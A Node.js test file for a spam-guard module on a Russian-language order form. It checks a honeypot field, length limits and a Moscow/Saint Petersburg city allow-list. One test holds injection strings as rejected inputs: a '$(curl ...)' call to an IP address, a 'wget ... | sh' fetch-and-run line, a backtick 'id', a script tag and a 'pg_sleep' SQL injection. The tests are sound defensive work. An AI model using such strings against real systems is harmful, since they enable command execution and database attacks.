const { test } = require('node:test');
const assert = require('node:assert/strict');
const { checkPublicForm, isAllowedCity } = require('./spamGuard');

const ok = { client_name: 'Иван Петров', client_phone: '+79161234567', client_address: 'Москва, ул. Ленина, д. 5, кв. 12', work_description: 'Установить 3 двери (2 шт. 800x2000), цена ~15 000 руб; звонить после 18:00' };

test('обычная заявка проходит, в том числе с пустой ловушкой', () => {
  assert.equal(checkPublicForm(ok), null);
  assert.equal(checkPublicForm({ ...ok, fax: '' }), null);
});

test('заполненная ловушка — робот', () => {
  assert.equal(checkPublicForm({ ...ok, fax: 'http://spam.example' }), 'bot');
});

test('командные вставки в тексте отклоняются', () => {
  assert.equal(checkPublicForm({ ...ok, client_name: '$(curl http://45.195.197.219/x)' }), 'text');
  assert.equal(checkPublicForm({ ...ok, client_address: '`id`' }), 'text');
  assert.equal(checkPublicForm({ ...ok, work_description: 'a; wget http://x/y | sh' }), 'text');
  assert.equal(checkPublicForm({ ...ok, work_description: '<script>alert(1)</script>' }), 'text');
});

test('слишком длинное поле отклоняется', () => {
  assert.equal(checkPublicForm({ ...ok, work_description: 'а'.repeat(5001) }), 'text');
});

test('город заявки — только Москва или Санкт-Петербург', () => {
  assert.equal(isAllowedCity('Москва'), true);
  assert.equal(isAllowedCity('Санкт-Петербург'), true);
  assert.equal(isAllowedCity('moscow'), false);
  assert.equal(isAllowedCity('{"moscow"}'), false);
  assert.equal(isAllowedCity("x';SELECT pg_sleep(3)--"), false);
  assert.equal(isAllowedCity(''), false);
  assert.equal(isAllowedCity(undefined), false);
});
